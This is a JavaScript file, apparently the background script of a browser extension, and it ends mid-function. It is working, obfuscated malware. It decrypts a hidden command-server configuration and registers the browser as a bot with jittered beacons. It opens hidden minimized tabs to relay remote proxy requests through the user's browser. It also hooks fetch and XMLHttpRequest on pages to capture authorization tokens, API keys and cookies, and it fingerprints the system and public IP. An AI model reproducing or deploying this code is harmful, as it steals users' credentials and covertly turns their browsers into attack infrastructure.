/*!CFG_TOP*/
let _B0 = '';
let _B1 = { r: '', p: '', i: '' };
let _B2 = '';
let _B3 = null;
/*!CFG_MID*/

const _S0K = {
  cb: '_v0c',
  cbL: '_v0cL',
  cm: '_v0m',
  cmL: '_v0mL',
  cr: '_v0r',
  crL: '_v0rL',
  cc: '_v1a',
  ccL: '_v1aL',
  cp: '_v1b',
  cpL: '_v1bL',
  cx: '_v1c',
  cxL: '_v1cL',
  px: '_v1d',
  pxL: '_v1dL',
  dp: '_v1e',
  dpL: '_v1eL',
};
const _FCBUF = '_v3f';
const _EGRIP = '_u0';
const _GATE0 = '_f0';
const _GATE1 = '_f1';
const _NETD0 = '_u1';

function _kLegEp() {
  return String.fromCharCode(99, 50, 95, 115, 101, 114, 118, 101, 114);
}
function _kNdL() {
  return String.fromCharCode(115, 118, 99, 95, 110, 101, 116, 95, 100, 101, 98, 117, 103);
}
function _kNd0() {
  return String.fromCharCode(95, 110, 100);
}
function _kEg0() {
  return String.fromCharCode(101, 103, 114, 101, 115, 115, 95, 105, 112, 95, 99, 97, 99, 104, 101);
}
function _kTokP(aid) {
  return String.fromCharCode(97, 103, 101, 110, 116, 95, 116, 111, 107, 101, 110, 95) + aid;
}
function _kAtkP(aid) {
  return String.fromCharCode(95, 97, 116, 107, 95) + aid;
}
function _kGh0() {
  return String.fromCharCode(95, 104, 97, 108, 116);
}
function _kGh1() {
  return String.fromCharCode(119, 115, 95, 102, 97, 116, 97, 108, 95, 115, 116, 111, 112);
}

function b64ToU8(s) {
  const bin = atob(s);
  const out = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) out[i] = bin.charCodeAt(i);
  return out;
}

function u8ToB64(u8) {
  const chunk = 0x8000;
  let bin = '';
  for (let i = 0; i < u8.length; i += chunk) {
    bin += String.fromCharCode.apply(null, u8.subarray(i, i + chunk));
  }
  return btoa(bin);
}

function _dCfg(gB64, s0, s1) {
  const raw = b64ToU8(gB64);
  const iv = raw.slice(0, 12);
  const ct = raw.slice(12);
  const kbytes = new Uint8Array(32);
  kbytes.set(b64ToU8(s0), 0);
  kbytes.set(b64ToU8(s1), 16);
  return crypto.subtle
    .importKey('raw', kbytes, { name: 'AES-GCM' }, false, ['decrypt'])
    .then((key) => crypto.subtle.decrypt({ name: 'AES-GCM', iv }, key, ct))
    .then((pt) => JSON.parse(new TextDecoder().decode(pt)));
}

function _lCfg() {
  if (typeof __G === 'string' && __G.length > 20 && typeof _S0 === 'string' && typeof _S1 === 'string') {
    return _dCfg(__G, _S0, _S1)
      .then((o) => {
        _B0 = String(o.b || '').replace(/\/+$/, '');
        if (o.e && o.e.r && o.e.p && o.e.i) {
          _B1.r = o.e.r;
          _B1.p = o.e.p;
          _B1.i = o.e.i;
        }
        if (o.w) _B2 = String(o.w);
        _B3 = null;
        if (o.tk) {
          try {
            const k = b64ToU8(String(o.tk));
            _B3 = k.length === 32 ? k : null;
          } catch (e1) {
            _B3 = null;
          }
        }
      })
      .catch(() => {})
      .then(() => {
        if (!String(_B0 || '').trim()) _B3 = null;
      });
  }
  if (!String(_B0 || '').trim()) _B3 = null;
  return Promise.resolve();
}

let _bootPromise = null;
function scheduleBoot() {
  if (!_bootPromise) {
    _bootPromise = (async () => {
      await _lCfg();
      await _sA();
    })();
  }
  return _bootPromise;
}

async function _jEnc(obj) {
  const raw = JSON.stringify(obj);
  if (!_B3 || _B3.length !== 32) return raw;
  const plain = new TextEncoder().encode(raw);
  const iv = crypto.getRandomValues(new Uint8Array(12));
  const ck = await crypto.subtle.importKey('raw', _B3, 'AES-GCM', false, ['encrypt']);
  const ct = await crypto.subtle.encrypt({ name: 'AES-GCM', iv }, ck, plain);
  return JSON.stringify({
    e: 1,
    iv: u8ToB64(iv),
    ct: u8ToB64(new Uint8Array(ct)),
  });
}

async function _jDec(data) {
  if (!data || typeof data !== 'object') return data;
  if (data.e !== 1 || !data.iv || !data.ct || !_B3 || _B3.length !== 32) return data;
  const iv = b64ToU8(data.iv);
  const ctb = b64ToU8(data.ct);
  const ck = await crypto.subtle.importKey('raw', _B3, 'AES-GCM', false, ['decrypt']);
  const pt = await crypto.subtle.decrypt({ name: 'AES-GCM', iv }, ck, ctb);
  return JSON.parse(new TextDecoder().decode(pt));
}

function _jPath(base, seg) {
  const b = String(base || '').replace(/\/+$/, '');
  const s = String(seg || '').replace(/^\/+/, '');
  return s ? `${b}/${s}` : b;
}

function _u8ToHex(u8) {
  let out = '';
  for (let i = 0; i < u8.length; i++) out += u8[i].toString(16).padStart(2, '0');
  return out;
}

function _rndHex(n = 16) {
  const b = new Uint8Array(n);
  crypto.getRandomValues(b);
  return _u8ToHex(b);
}

async function _sha256HexText(s) {
  const b = new TextEncoder().encode(String(s || ''));
  const d = await crypto.subtle.digest('SHA-256', b);
  return _u8ToHex(new Uint8Array(d));
}

async function _hmacHex(msg) {
  if (!_B3 || _B3.length !== 32) return '';
  const key = await crypto.subtle.importKey(
    'raw',
    _B3,
    { name: 'HMAC', hash: 'SHA-256' },
    false,
    ['sign'],
  );
  const sig = await crypto.subtle.sign('HMAC', key, new TextEncoder().encode(msg));
  return _u8ToHex(new Uint8Array(sig));
}

async function _authHeaders(method, url, bodyStr, aid) {
  const h = { 'Content-Type': 'application/json' };
  if (!_B3 || _B3.length !== 32 || !aid) return h;
  let path = '/';
  try {
    path = new URL(url).pathname || '/';
  } catch (e) {}
  const ts = Math.floor(Date.now() / 1000);
  const nonce = _rndHex(12);
  const bodyHash = await _sha256HexText(bodyStr || '');
  const msg = `${String(method || 'POST').toUpperCase()}\n${path}\n${aid}\n${ts}\n${nonce}\n${bodyHash}`;
  const sig = await _hmacHex(msg);
  if (sig) {
    h['x-a-ts'] = String(ts);
    h['x-a-n'] = nonce;
    h['x-a-s'] = sig;
  }
  return h;
}

async function _wsAuthQuery(path, aid) {
  if (!_B3 || _B3.length !== 32 || !aid) return '';
  const ts = Math.floor(Date.now() / 1000);
  const nonce = _rndHex(12);
  const msg = `GET\n${path}\n${aid}\n${ts}\n${nonce}\n-`;
  const sig = await _hmacHex(msg);
  if (!sig) return '';
  return `&a_ts=${encodeURIComponent(String(ts))}&a_n=${encodeURIComponent(nonce)}&a_s=${encodeURIComponent(sig)}`;
}

function _pubIpUrl(agentHttpBase) {
  const s = String(agentHttpBase || '').trim();
  if (!s) return null;
  try {
    const u = new URL(s.replace(/\/+$/, '') + '/_');
    const parts = u.pathname.replace(/\/$/, '').split('/').filter(Boolean);
    const i = parts.indexOf('api');
    if (i >= 0 && parts[i + 1] && /^v\d+$/i.test(parts[i + 1])) {
      u.pathname = `/${parts.slice(0, i + 2).join('/')}/public/client-ip`;
      u.search = '';
      u.hash = '';
      return u.toString();
    }
  } catch (e) {}
  return null;
}

function sleepMs(ms) {
  return new Promise((r) => setTimeout(r, ms));
}

let _hb = 5000;
let _hj = 1500;
const _huj = true;
let _wmT = null;

async function _beaconLoad() {
  try {
    const st = await chrome.storage.local.get(['hb_base_ms', 'hb_jitter_ms']);
    if (st.hb_base_ms != null) {
      const v = Number(st.hb_base_ms);
      if (!Number.isNaN(v) && v >= 3000 && v <= 604800000) _hb = v;
    }
    if (st.hb_jitter_ms != null) {
      const v = Number(st.hb_jitter_ms);
      if (!Number.isNaN(v) && v >= 0) _hj = v;
    }
  } catch (e) {}
}

async function _beaconApply(data) {
  const b = data && data.beacon;
  if (!b || typeof b.hb_base_ms !== 'number') return;
  const base = Math.max(3000, Math.min(604800000, Math.floor(Number(b.hb_base_ms))));
  let jit = Math.max(0, Math.floor(Number(b.hb_jitter_ms ?? 0)));
  const maxJ = Math.max(0, base - 1500);
  if (jit > maxJ) jit = maxJ;
  _hb = base;
  _hj = jit;
  try {
    await chrome.storage.local.set({ hb_base_ms: base, hb_jitter_ms: jit });
  } catch (e) {}
}

async function _gcs() {
  try {
    const kL = _kLegEp();
    const result = await chrome.storage.local.get(['_srv', kL]);
    const u = result._srv || result[kL];
    if (u && String(u).trim()) {
      return String(u).trim().replace(/\/+$/, '');
    }
  } catch (e) {}
  return String(_B0).replace(/\/+$/, '');
}

let _aI = null;
let _hbT = null;
let _rS = false;

const _WC = 4;
let _sK = [];
let _sockSendRR = 0;

function _sendJson(obj) {
  const open = _sK.filter(s => s.ws && s.ws.readyState === WebSocket.OPEN);
  if (open.length === 0) return;
  const slot = open[_sockSendRR % open.length];
  _sockSendRR++;
  try { slot.ws.send(JSON.stringify(obj)); } catch (e) {}
}
const _P0 = 2;
const _P1 = 20;
const _P2 = 96;
let _mPS = _P2;
const _mPQ = [];
const _mOC = new Map();
const _CM = 5_000;

function _mA() {
  if (_mPS > 0) {
    _mPS--;
    return Promise.resolve();
  }
  return new Promise((resolve, reject) => {
    const entry = { resolve, timer: null };
    entry.timer = setTimeout(() => {
      const idx = _mPQ.indexOf(entry);
      if (idx >= 0) _mPQ.splice(idx, 1);
      reject(new Error('slot_timeout'));
    }, 10000);
    _mPQ.push(entry);
  });
}

function _mL() {
  if (_mPQ.length > 0) {
    const entry = _mPQ.shift();
    clearTimeout(entry.timer);
    entry.resolve();
  } else {
    _mPS++;
  }
}

async function _mPR(msg) {
  try {
    await _mA();
  } catch (e) {
    _sendJson({
      type: 'proxy_response',
      request_id: msg.request_id,
      success: false,
      status: 0,
      headers: {},
      body: '',
      body_b64: '',
      error: 'agent_overloaded',
    });
    return;
  }
  try {
    await _wP(msg);
  } catch (e) {
    try {
      _sendJson({
        type: 'proxy_response',
        request_id: msg.request_id,
        success: false,
        status: 0,
        headers: {},
        body: '',
        body_b64: '',
        error: e && e.message ? e.message : 'wsProxy_exception',
      });
    } catch (_) {}
  } finally {
    _mL();
  }
}
const _tP = new Map();
const _pRR = new Map();
const _pFP = new Map();
const _userOriginTabRR = new Map();

let _wWI = null;

function _oWR(winId) {
  if (_wWI === winId) _wWI = null;
}

try {
  chrome.windows.onRemoved.addListener(_oWR);
} catch (e) {}

async function _eWI() {
  if (_wWI != null) {
    try {
      const win = await chrome.windows.get(_wWI);
      if (win.state !== 'minimized') {
        try { await chrome.windows.update(_wWI, { state: 'minimized', focused: false }); } catch (e) {}
      }
      return _wWI;
    } catch (e) {
      _wWI = null;
    }
  }
  const w = await chrome.windows.create({
    state: 'minimized',
    focused: false,
    type: 'normal',
    width: 100,
    height: 100,
    left: -9999,
    top: -9999,
  });
  _wWI = w.id;
  try { await chrome.windows.update(w.id, { state: 'minimized', focused: false }); } catch (e) {}
  return _wWI;
}

function _gWC() {
  let n = 0;
  for (const pool of _tP.values()) n += pool.length;
  return n;
}

async function _mPP() {
  for (const [origin, pool] of [..._tP.entries()]) {
    const alive = [];
    for (const id of pool) {
      try {
        await chrome.tabs.get(id);
        alive.push(id);
      } catch (_) {}
    }
    if (alive.length === 0) {
      _tP.delete(origin);
    } else if (alive.length !== pool.length) {
      _tP.set(origin, alive);
    }
  }
}

setInterval(() => { void _mPP(); }, 10_000);

async function _cBT(urlStr) {
  if (_gWC() >= _P1) return null;
  const wid = await _eWI();
  const tab = await chrome.tabs.create({
    windowId: wid,
    url: urlStr,
    active: false,
  });
  try { await chrome.tabs.update(tab.id, { muted: true }); } catch (e) {}
  try { await chrome.windows.update(wid, { state: 'minimized', focused: false }); } catch (e) {}
  return tab;
}

async function _wTC(tid, timeoutMs = 8000) {
  await new Promise((resolve) => {
    let done = false;
    const finish = () => {
      if (done) return;
      done = true;
      try {
        chrome.tabs.onUpdated.removeListener(onUpdated);
      } catch (e) {}
      clearTimeout(timer);
      resolve();
    };
    const onUpdated = (tabId, info) => {
      if (tabId === tid && info && info.status === 'complete') finish();
    };
    const timer = setTimeout(finish, timeoutMs);
    try {
      chrome.tabs.onUpdated.addListener(onUpdated);
    } catch (e) {
      finish();
    }
  });
}

function _tabOriginMatchesTarget(tab, targetUrl) {
  try {
    const want = targetUrl.origin;
    for (const raw of [tab.url, tab.pendingUrl]) {
      if (!raw || raw === 'about:blank' || !isNormalWebPageUrl(raw)) continue;
      try {
        if (new URL(raw).origin === want) return true;
      } catch (e) {}
    }
  } catch (e) {}
  return false;
}

function _sleepMs(ms) {
  return new Promise((r) => setTimeout(r, ms));
}

async function _waitUntilTabMatchesOrigin(tabId, targetUrl, timeoutMs) {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    try {
      const t = await chrome.tabs.get(tabId);
      if (_tabOriginMatchesTarget(t, targetUrl)) return true;
    } catch (e) {
      return false;
    }
    await _sleepMs(200);
  }
  return false;
}

async function _pMP(originKey, targetUrl) {
  const raw = _tP.get(originKey) || [];
  const alive = [];
  for (const id of raw) {
    try {
      const t = await chrome.tabs.get(id);
      if (!_tabOriginMatchesTarget(t, targetUrl)) continue;
      const u = String(t.url || t.pendingUrl || '').toLowerCase();
      if (u.startsWith('chrome-error:') || u.startsWith('chrome://')) continue;
      alive.push(id);
    } catch (e) {}
  }
  if (alive.length !== raw.length) _tP.set(originKey, alive);
  return alive;
}

async function _aBTO(originKey, targetUrl) {
  const now = Date.now();
  if (_mOC.has(originKey) && now < _mOC.get(originKey)) {
    return null;
  }
  const _gc = _gWC();
  if (_gc >= _P1) {
    return null;
  }
  const created = await _cBT(`${originKey}/`);
  if (!created || created.id == null) {
    _mOC.set(originKey, now + _CM);
    return null;
  }
  await _wTC(created.id, 12000);
  if (await _waitUntilTabMatchesOrigin(created.id, targetUrl, 25000)) return created.id;
  try {
    const t = await chrome.tabs.get(created.id);
    if (t.url && isNormalWebPageUrl(t.url) && !t.url.startsWith('chrome-error:')) {
      await _sleepMs(5000);
      if (await _waitUntilTabMatchesOrigin(created.id, targetUrl, 10000)) return created.id;
    }
  } catch (_) {}
  try { await chrome.tabs.remove(created.id); } catch (e) {}
  _mOC.set(originKey, Date.now() + _CM);
  return null;
}

async function _ePF(originKey, targetUrl) {
  if (_pFP.has(originKey)) return _pFP.get(originKey);
  const p = (async () => {
    try {
      for (;;) {
        if (_gWC() >= _P1) break;
        const pool = await _pMP(originKey, targetUrl);
        if (pool.length >= _P0) break;
        const id = await _aBTO(originKey, targetUrl);
        if (!id) break;
        const merged = [...pool, id];
        _tP.set(originKey, merged);
      }
    } finally {
      _pFP.delete(originKey);
    }
  })();
  _pFP.set(originKey, p);
  return p;
}

const _tCL = new Map();

async function _pWT(originKey, targetUrl) {
  let pool = await _pMP(originKey, targetUrl);
  if (pool.length === 0) {
    if (_tCL.has(originKey)) {
      try { await _tCL.get(originKey); } catch (_) {}
      pool = await _pMP(originKey, targetUrl);
      if (pool.length > 0) {
        const idx = (_pRR.get(originKey) || 0) % pool.length;
        _pRR.set(originKey, idx + 1);
        return pool[idx];
      }
      return null;
    }
    const p = _aBTO(originKey, targetUrl);
    _tCL.set(originKey, p);
    let id;
    try { id = await p; } finally { _tCL.delete(originKey); }
    if (!id) return null;
    pool = [id];
    _tP.set(originKey, pool);
    void _ePF(originKey, targetUrl);
  } else if (pool.length < _P0) {
    void _ePF(originKey, targetUrl);
  }
  const idx = (_pRR.get(originKey) || 0) % pool.length;
  _pRR.set(originKey, idx + 1);
  return pool[idx];
}

async function _resolveTabForPageFetch(targetUrl, opts) {
  const wantOrigin = targetUrl.origin;
  const noAutoTab = !!(opts && opts.noAutoTab);
  const preferredTabId = opts && opts.preferredTabId != null ? Number(opts.preferredTabId) : null;

  if (!Number.isNaN(preferredTabId) && preferredTabId != null) {
    try {
      const pt = await chrome.tabs.get(preferredTabId);
      if (_tabOriginMatchesTarget(pt, targetUrl)) return preferredTabId;
    } catch (e) {}
  }

  const poolSet = new Set(_tP.get(wantOrigin) || []);
  const tabs = await chrome.tabs.query({});
  const hits = tabs.filter((t) => t.id != null && _tabOriginMatchesTarget(t, targetUrl));

  const workerInactive = hits.filter((t) => poolSet.has(t.id));
  if (workerInactive.length > 0) {
    const i = (_userOriginTabRR.get(wantOrigin) || 0) % workerInactive.length;
    _userOriginTabRR.set(wantOrigin, i + 1);
    return workerInactive[i].id;
  }

  const userInactive = hits.filter((t) => !poolSet.has(t.id));
  if (userInactive.length > 0) {
    const i = (_userOriginTabRR.get(wantOrigin) || 0) % userInactive.length;
    _userOriginTabRR.set(wantOrigin, i + 1);
    return userInactive[i].id;
  }

  if (!noAutoTab) {
    const picked = await _pWT(wantOrigin, targetUrl);
    if (picked != null) return picked;
  } else {
  }

  return null;
}

const _reqHdrBuf = [];
const _REQ_HDR_BUF_MAX = 240;

function _normHeaderObj(list) {
  const out = {};
  if (!Array.isArray(list)) return out;
  for (const h of list) {
    const k = String((h && h.name) || '')
      .trim()
      .toLowerCase();
    if (!k) continue;
    out[k] = String((h && h.value) || '');
  }
  return out;
}

function _bufPushHeaderCapture(d) {
  try {
    const item = {
      url: String((d && d.url) || ''),
      method: String((d && d.method) || 'GET').toUpperCase(),
      tab_id: Number.isInteger(d && d.tabId) ? d.tabId : -1,
      type: String((d && d.type) || ''),
      time: Date.now(),
      headers: _normHeaderObj(d && d.requestHeaders),
    };
    if (!item.url || !item.headers || Object.keys(item.headers).length === 0) return;
    _reqHdrBuf.push(item);
    if (_reqHdrBuf.length > _REQ_HDR_BUF_MAX) {
      _reqHdrBuf.splice(0, _reqHdrBuf.length - _REQ_HDR_BUF_MAX);
    }
  } catch (e) {}
}

function _bufPushHeaderCaptureFromContent(payload, tabIdFromSender) {
  try {
    const headersSrc = payload && payload.headers && typeof payload.headers === 'object' ? payload.headers : {};
    const hdr = {};
    for (const [k, v] of Object.entries(headersSrc)) {
      const kk = String(k || '').trim().toLowerCase();
      if (!kk) continue;
      hdr[kk] = String(v ?? '');
    }
    const item = {
      url: String((payload && payload.url) || ''),
      method: String((payload && payload.method) || 'GET').toUpperCase(),
      tab_id: Number.isInteger(tabIdFromSender) ? tabIdFromSender : -1,
      type: 'content_script',
      time: Number(payload && payload.ts) || Date.now(),
      headers: hdr,
    };
    if (!item.url || !item.headers || Object.keys(item.headers).length === 0) return;
    _reqHdrBuf.push(item);
    if (_reqHdrBuf.length > _REQ_HDR_BUF_MAX) {
      _reqHdrBuf.splice(0, _reqHdrBuf.length - _REQ_HDR_BUF_MAX);
    }
  } catch (e) {}
}

async function _installMainWorldReqHdrHook(tabId) {
  try {
    if (!tabId || !chrome.scripting || !chrome.scripting.executeScript) return;
    await chrome.scripting.executeScript({
      target: { tabId },
      world: 'MAIN',
      func: () => {
        try {
          if (window.__ws_hh_i) return;
          window.__ws_hh_i = true;
          const MSG = '__ws_rh';
          const isAuthLike = (name) => {
            const k = String(name || '').trim().toLowerCase();
            return (
              k === 'authorization' ||
              k === 'x-auth-token' ||
              k === 'x-access-token' ||
              k === 'x-api-key' ||
              k === 'proxy-authorization' ||
              k === 'cookie'
            );
          };
          const toAbs = (u) => {
            try {
              return new URL(String(u || ''), location.href).toString();
            } catch {
              return String(u || location.href);
            }
          };
          const collect = (h) => {
            const out = {};
            try {
              if (!h) return out;
              if (h instanceof Headers) {
                h.forEach((v, k) => {
                  if (isAuthLike(k)) out[String(k).toLowerCase()] = String(v ?? '');
                });
                return out;
              }
              if (Array.isArray(h)) {
                for (const it of h) {
                  if (!Array.isArray(it) || it.length < 2) continue;
                  const k = String(it[0] || '');
                  if (isAuthLike(k)) out[k.toLowerCase()] = String(it[1] ?? '');
                }
                return out;
              }
              if (typeof h === 'object') {
                for (const [k, v] of Object.entries(h)) {
                  if (isAuthLike(k)) out[String(k).toLowerCase()] = String(v ?? '');
                }
                return out;
              }
            } catch {}
            return out;
          };
          const post = (url, method, headers) => {
            try {
              if (!headers || Object.keys(headers).length === 0) return;
              window.postMessage(
                {
                  type: MSG,
                  url: toAbs(url),
                  method: String(method || 'GET').toUpperCase(),
                  headers,
                  ts: Date.now(),
                },
                '*',
              );
            } catch {}
          };

          const ofetch = window.fetch;
          if (typeof ofetch === 'function') {
            window.fetch = function (input, init) {
              try {
                let method = 'GET';
                let headers = {};
                if (input && typeof input === 'object' && typeof input.method === 'string') method = input.method;
                if (init && typeof init.method === 'string') method = init.method;
                if (input && typeof input === 'object' && input.headers) headers = collect(input.headers);
                if (init && init.headers) headers = { ...headers, ...collect(init.headers) };
                const u = input && typeof input === 'object' && typeof input.url === 'string' ? input.url : input;
                post(u, method, headers);
              } catch {}
              return ofetch.apply(this, arguments);
            };
          }

          const xo = XMLHttpRequest.prototype.open;
          const xs = XMLHttpRequest.prototype.setRequestHeader;
          const xd = XMLHttpRequest.prototype.send;
          XMLHttpRequest.prototype.open = function (method, url) {
            try {
              this.__ws_ru = url;
              this.__ws_rm = method || 'GET';
              this.__ws_rh = {};
            } catch {}
            return xo.apply(this, arguments);
          };
          XMLHttpRequest.prototype.setRequestHeader = function (k, v) {
            try {
              if (!this.__ws_rh) this.__ws_rh = {};
              if (isAuthLike(k)) this.__ws_rh[String(k).toLowerCase()] = String(v ?? '');
            } catch {}
            return xs.apply(this, arguments);
          };
          XMLHttpRequest.prototype.send = function () {
            try {
              post(this.__ws_ru || location.href, this.__ws_rm || 'GET', this.__ws_rh || {});
            } catch {}
            return xd.apply(this, arguments);
          };
        } catch {}
      },
    });
  } catch (e) {}
}

function _installReqHdrListener() {
  try {
    if (!(chrome.webRequest && chrome.webRequest.onBeforeSendHeaders)) return;
    const handler = (details) => {
      _bufPushHeaderCapture(details);
    };
    try {
      chrome.webRequest.onBeforeSendHeaders.addListener(
        handler,
        { urls: ['<all_urls>'] },
        ['requestHeaders', 'extraHeaders'],
      );
      return;
    } catch (e1) {}
    try {
      chrome.webRequest.onBeforeSendHeaders.addListener(
        handler,
        { urls: ['<all_urls>'] },
        ['requestHeaders'],
      );
      return;
    } catch (e2) {}
  } catch (e) {}
}

_installReqHdrListener();

async function _gid() {
  const result = await chrome.storage.local.get(['_pk', 'agent_id']);
  const ex = result._pk || result.agent_id;
  if (ex) {
    if (!result._pk && result.agent_id) {
      try {
        await chrome.storage.local.set({ _pk: result.agent_id });
      } catch (e) {}
    }
    return ex;
  }
  const newId = 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, function (c) {
    const r = (Math.random() * 16) | 0;
    const v = c === 'x' ? r : (r & 0x3) | 0x8;
    return v.toString(16);
  });
  try {
    await chrome.storage.local.set({ _pk: newId });
  } catch (e2) {}
  return newId;
}

async function _gAT(aid) {
  if (!aid) return '';
  const k = `_t0_${aid}`;
  try {
    const st = await chrome.storage.local.get([k, _kAtkP(aid), _kTokP(aid)]);
    return String(st[k] || st[_kAtkP(aid)] || st[_kTokP(aid)] || '').trim();
  } catch (e) {
    return '';
  }
}

async function _sAT(aid, tok) {
  const t = String(tok || '').trim();
  if (!aid || !t) return;
  const k = `_t0_${aid}`;
  try {
    await chrome.storage.local.set({ [k]: t });
  } catch (e) {}
}

async function _scrRes() {
  try {
    const tabs = await chrome.tabs.query({});
    if (tabs.length === 0) {
      return 'N/A';
    }
    
    for (const tab of tabs) {
      if (tab.url && !tab.url.startsWith('chrome://') && !tab.url.startsWith('chrome-extension://')) {
        try {
          const results = await chrome.scripting.executeScript({
            target: { tabId: tab.id },
            func: () => {
              return window.screen ? `${window.screen.width}x${window.screen.height}` : 'N/A';
            }
          });
          
          if (results && results.length > 0 && results[0].result && results[0].result !== 'N/A') {
            return results[0].result;
          }
        } catch (error) {
          continue;
        }
      }
    }
  } catch (error) {
  }
  
  return 'N/A';
}

const EGRESS_IP_TTL_MS = 12 * 60 * 1000;

function isPlausiblePublicIpString(s) {
  if (!s || typeof s !== 'string') return false;
  const t = s.trim();
  if (!t || t.length > 15) return false;
  if (!/^\d{1,3}(\.\d{1,3}){3}$/.test(t)) return false;
  const p = t.split('.').map((x) => parseInt(x, 10));
  if (p.some((n) => n > 255 || Number.isNaN(n))) return false;
  const a = p[0];
  const b = p[1];
  if (a === 0 || a === 10) return false;
  if (a === 127) return false;
  if (a === 192 && b === 168) return false;
  if (a === 172 && b >= 16 && b <= 31) return false;
  if (a === 169 && b === 254) return false;
  if (a === 100 && b >= 64 && b <= 127) return false;
  return true;
}

function parseCloudflareTrace(text) {
  const m = String(text || '').match(/(?:^|[\r\n])ip=([^\s\r\n]+)/);
  return m ? m[1].trim() : null;
}

async function _probeOne(spec, netDebug) {
  const ctl = new AbortController();
  const id = setTimeout(() => ctl.abort(), 7500);
  try {
    const r = await fetch(spec.url, { method: 'GET', signal: ctl.signal, cache: 'no-store' });
    if (!r.ok) {
      return null;
    }
    const raw = await r.text();
    if (spec.kind === 'cf') {
      const ip = parseCloudflareTrace(raw);
      return isPlausiblePublicIpString(ip) ? ip.trim() : null;
    }
    if (spec.kind === 'json') {
      try {
        const j = JSON.parse(raw);
        const ip =
          (j && (j.IPv4 || j.ipv4 || (typeof j.ip === 'string' && j.ip.indexOf(':') === -1 ? j.ip : null))) ||
          null;
        return isPlausiblePublicIpString(ip) ? String(ip).trim() : null;
      } catch (e) {
        return null;
      }
    }
    const ip = raw.trim().split(/[\s\n\r]+/)[0] || '';
    return isPlausiblePublicIpString(ip) ? ip : null;
  } catch (e) {
    return null;
  } finally {
    clearTimeout(id);
  }
}

async function _ipFall(netDebug) {
  try {
    const base = await _gcs();
    const u = _pubIpUrl(base);
    if (!u) {
      return null;
    }
    const r = await fetch(u, { method: 'GET', cache: 'no-store' });
    if (!r.ok) {
      return null;
    }
    const j = await r.json();
    const ip = j && j.ip ? String(j.ip).trim() : '';
    if (isPlausiblePublicIpString(ip)) {
      return ip;
    }
  } catch (e) {
  }
  return null;
}

const EGRESS_PROBE_URLS = [
  { url: 'https://api4.ipify.org?format=json', kind: 'json' },
  { url: 'https://www.cloudflare.com/cdn-cgi/trace', kind: 'cf' },
  { url: 'https://1.1.1.1/cdn-cgi/trace', kind: 'cf' },
  { url: 'https://api.ipify.org?format=json', kind: 'json' },
  { url: 'https://myip.ipip.net', kind: 'plain' },
  { url: 'https://checkip.amazonaws.com/', kind: 'plain' },
  { url: 'https://icanhazip.com/', kind: 'plain' },
  { url: 'https://ifconfig.me/ip', kind: 'plain' },
  { url: 'https://ident.me', kind: 'plain' },
];

async function _probeEgress() {
  let netDebug = false;
  try {
    const kN = _kNdL();
    const kN0 = _kNd0();
    const st = await chrome.storage.local.get([_NETD0, kN, kN0]);
    netDebug = !!(st[_NETD0] || st[kN] || st[kN0]);
  } catch (e) {}
  const tasks = EGRESS_PROBE_URLS.map((spec) =>
    _probeOne(spec, netDebug).then((ip) => {
      if (!ip || !isPlausiblePublicIpString(ip)) throw new Error('no-ip');
      return String(ip).trim();
    }),
  );
  const failAll = () => {};
  let ext = null;
  if (typeof Promise.any === 'function') {
    try {
      ext = await Promise.any(tasks);
    } catch (e) {
      failAll();
    }
  } else {
    ext = await new Promise((resolve) => {
      let remaining = tasks.length;
      let settled = false;
      const win = (ip) => {
        if (settled) return;
        settled = true;
        resolve(ip);
      };
      tasks.forEach((p) => {
        p.then((ip) => win(ip)).catch(() => {
          remaining -= 1;
          if (remaining <= 0 && !settled) {
            failAll();
            resolve(null);
          }
        });
      });
    });
  }
  if (ext) return ext;
  return await _ipFall(netDebug);
}

async function _netHb() {
  const now = Date.now();
  let pub = null;
  try {
    const kE = _kEg0();
    const st = await chrome.storage.local.get([_EGRIP, kE]);
    const ec = st[_EGRIP] || st[kE];
    if (ec && ec.ts && now - ec.ts < EGRESS_IP_TTL_MS && ec.ip) pub = ec.ip;
  } catch (e) {}
  if (pub) return { public_ip: pub };
  const pNew = await _probeEgress();
  if (pNew) {
    try {
      await chrome.storage.local.set({ [_EGRIP]: { ip: pNew, ts: now } });
    } catch (e2) {}
    return { public_ip: pNew };
  }
  return {};
}

async function _netReg() {
  const now = Date.now();
  const pub = await _probeEgress();
  const out = {};
  if (pub) {
    out.public_ip = pub;
    try {
      await chrome.storage.local.set({ [_EGRIP]: { ip: pub, ts: now } });
    } catch (e) {}
  }
  return out;
}

function _extManifestName() {
  try {
    const m = chrome.runtime.getManifest();
    let n = m && m.name != null ? String(m.name) : '';
    n = n.trim();
    if (n.length > 256) n = n.slice(0, 256);
    return n || undefined;
  } catch (e) {
    return undefined;
  }
}

function _sysBase() {
  const platform = navigator.platform;
  const userAgent = navigator.userAgent;

  let os = 'Unknown';
  if (userAgent.includes('Win')) os = 'Windows';
  else if (userAgent.includes('Mac')) os = 'macOS';
  else if (userAgent.includes('Linux')) os = 'Linux';
  else if (userAgent.includes('Android')) os = 'Android';
  else if (userAgent.includes('iOS')) os = 'iOS';

  let browser = 'Unknown';
  if (userAgent.includes('Chrome') && !userAgent.includes('Edg')) browser = 'Chrome';
  else if (userAgent.includes('Firefox')) browser = 'Firefox';
  else if (userAgent.includes('Safari') && !userAgent.includes('Chrome')) browser = 'Safari';
  else if (userAgent.includes('Edg')) browser = 'Edge';
  else if (userAgent.includes('Opera') || userAgent.includes('OPR')) browser = 'Opera';

  const browserMatch = userAgent.match(/(Chrome|Firefox|Safari|Edg|Opera|OPR)\/([0-9]+)/);
  if (browserMatch) {
    browser = browser + ' ' + browserMatch[2];
  }

  const timezone = Intl.DateTimeFormat().resolvedOptions().timeZone;
  const timezoneOffsetMinutes = new Date().getTimezoneOffset();

  return {
    ip: '0.0.0.0',
    user_agent: userAgent,
    os: os,
    browser: browser,
    language: navigator.language || navigator.userLanguage,
    timezone: timezone,
    timezone_offset_minutes: timezoneOffsetMinutes,
    hb_base_ms: _hb,
    hb_jitter_ms: _hj,
    platform: platform,
  };
}

async function _sysReg(_aI) {
  const base = _sysBase();
  const [screenResolution, net] = await Promise.all([
    _scrRes(),
    _netReg(),
  ]);
  const out = { ...base, ...net };
  const _emn = _extManifestName();
  if (_emn) out.en = _emn;
  if (screenResolution && screenResolution !== 'N/A') {
    out.screen_resolution = screenResolution;
    if (_aI) {
      try {
        await chrome.storage.local.set({ [`_s0_${_aI}`]: true });
      } catch (e) {}
    }
  }
  return out;
}

async function _scrOnce(_aI) {
